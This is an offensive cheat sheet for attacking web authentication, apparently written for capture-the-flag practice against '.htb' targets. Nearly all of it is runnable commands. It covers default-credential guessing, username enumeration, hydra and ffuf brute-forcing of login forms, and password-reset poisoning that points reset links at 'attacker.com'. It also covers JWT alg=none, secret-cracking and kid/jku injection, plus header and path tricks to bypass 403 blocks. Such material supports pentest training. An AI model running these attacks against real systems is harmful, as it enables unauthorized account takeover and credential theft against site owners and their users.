# Authentication

## A. Credentials & Enumeration

### Default & weak credentials

Common default pairs to try first:

```
admin:admin
admin:password
admin:$URL... (check vendor docs / default creds lists)
root:root
administrator:administrator
guest:guest
```

```bash
curl -s -X POST $URL/login -d "username=admin&password=admin"
```

Check CMS/vendor default creds list:

```bash
searchsploit <product name> default password
```

---

### Username enumeration

Different error messages for valid vs invalid user:

```bash
curl -s -X POST $URL/login -d "username=admin&password=x" -o valid.html
curl -s -X POST $URL/login -d "username=doesnotexist&password=x" -o invalid.html
diff valid.html invalid.html
```

Timing difference (valid user takes longer):

```bash
for u in admin test guest; do /usr/bin/time -f "%e $u" curl -s -o /dev/null -X POST $URL/login -d "username=$u&password=x"; done
```

Password reset / register endpoint leaking existence:

```bash
curl -s -X POST $URL/forgot-password -d "email=admin@domain.htb"
curl -s -X POST $URL/register -d "username=admin"
```

Wordlist-based check:

```bash
ffuf -u $URL/login -X POST -d "username=FUZZ&password=x" -H "Content-Type: application/x-www-form-urlencoded" -w /usr/share/seclists/Usernames/top-usernames-shortlist.txt -fr "invalid user"
```

---

### Login brute-force

```bash
hydra -L users.txt -P /usr/share/wordlists/rockyou.txt $IP http-post-form "/login:username=^USER^&password=^PASS^:Invalid"
```

```bash
hydra -l admin -P /usr/share/wordlists/rockyou.txt $IP http-post-form "/login:username=^USER^&password=^PASS^:F=incorrect"
```

ffuf alternative with filter on failure response:

```bash
ffuf -u $URL/login -X POST -d "username=admin&password=FUZZ" -H "Content-Type: application/x-www-form-urlencoded" -w /usr/share/wordlists/rockyou.txt -fc 200 -fr "Invalid"
```

Watch for lockout / rate-limit, add delay if needed:

```bash
hydra -l admin -P passwords.txt $IP http-post-form "/login:username=^USER^&password=^PASS^:Invalid" -t 4 -W 2
```

---

## B. Session & Token

### Password reset poisoning

Host header injection into reset link:

```bash
curl -s -X POST $URL/forgot-password -H "Host: attacker.com" -d "email=victim@domain.htb"
```

X-Forwarded-Host:

```bash
curl -s -X POST $URL/forgot-password -H "X-Forwarded-Host: attacker.com" -d "email=victim@domain.htb"
```

Check reset token predictability (sequential, timestamp-based):

```bash
curl -s -X POST $URL/forgot-password -d "email=victim@domain.htb" # repeat, compare tokens
```

IDOR on reset confirm (swap token/user id):

```bash
curl -s "$URL/reset-password?token=<token>&user=1"
curl -s "$URL/reset-password?token=<token>&user=2"
```

---

### JWT & session manipulation

Decode:

```bash
echo "<jwt>" | cut -d '.' -f2 | base64 -d 2>/dev/null
jwt_tool <jwt> -T
```

alg=none attack:

```bash
jwt_tool <jwt> -X a
```

Crack weak HMAC secret:

```bash
jwt_tool <jwt> -C -d /usr/share/wordlists/rockyou.txt
hashcat -m 16500 jwt.txt /usr/share/wordlists/rockyou.txt
```

Tamper claims (role, user id) and re-sign if secret known:

```bash
jwt_tool <jwt> -T -S hs256 -p "<secret>"
```

kid / jku header injection:

```bash
jwt_tool <jwt> -X k    # kid SQLi/path traversal
jwt_tool <jwt> -X i    # jku injection
```

Session cookie: check for predictable value / privilege escalation by editing cookie:

```bash
curl -s $URL/dashboard -b "session=<modified_value>"
```

---

## C. Access Control Bypass

### 401/403 bypass

Path tricks:

```bash
curl -s $URL/admin/ -o /dev/null -w "%{http_code}\n"
curl -s $URL/admin/. -o /dev/null -w "%{http_code}\n"
curl -s $URL//admin// -o /dev/null -w "%{http_code}\n"
curl -s $URL/admin/..;/ -o /dev/null -w "%{http_code}\n"
curl -s $URL/%2e/admin -o /dev/null -w "%{http_code}\n"
```

Case change:

```bash
curl -s $URL/Admin -o /dev/null -w "%{http_code}\n"
curl -s $URL/ADMIN -o /dev/null -w "%{http_code}\n"
```

Header spoofing (internal access):

```bash
curl -s $URL/admin -H "X-Forwarded-For: 127.0.0.1"
curl -s $URL/admin -H "X-Originating-IP: 127.0.0.1"
curl -s $URL/admin -H "X-Remote-IP: 127.0.0.1"
curl -s $URL/admin -H "X-Custom-IP-Authorization: 127.0.0.1"
```

Method change:

```bash
curl -s -X POST $URL/admin -o /dev/null -w "%{http_code}\n"
curl -s -X HEAD $URL/admin -o /dev/null -w "%{http_code}\n"
curl -s -X TRACE $URL/admin -o /dev/null -w "%{http_code}\n"
```

Extra headers to override routing:

```bash
curl -s $URL/admin -H "X-Rewrite-URL: /admin"
curl -s $URL/admin -H "X-Override-URL: /admin"
```

---

## D. Wrap-up

### Triggers

| You see | Do next |
|---|---|
| "Invalid username" vs "Invalid password" | Username enumeration |
| Reset link in response body/headers | Password reset poisoning |
| JWT in cookie/header | Decode and test alg=none, weak secret |
| 403 on known path | Try path tricks and header spoofing |
| No lockout after failed logins | Brute-force with hydra |
| Registration echoes "user exists" | Username enumeration via register |
| Role/privilege in JWT payload | Tamper claim, re-sign if secret cracked |
| Session cookie is short/sequential | Try session fixation / prediction |

---

### Notes

- Always grab a baseline response (valid login) before diffing for enumeration.
- Rate-limit brute-force attempts to avoid lockouts if the box behaves like one.
- JWT `none` alg and weak secrets are the two fastest wins — check both before brute-forcing.
- 403 bypass tricks are app/server specific — try several, not just one.
- Keep a captured valid session/JWT to diff against a tampered one.
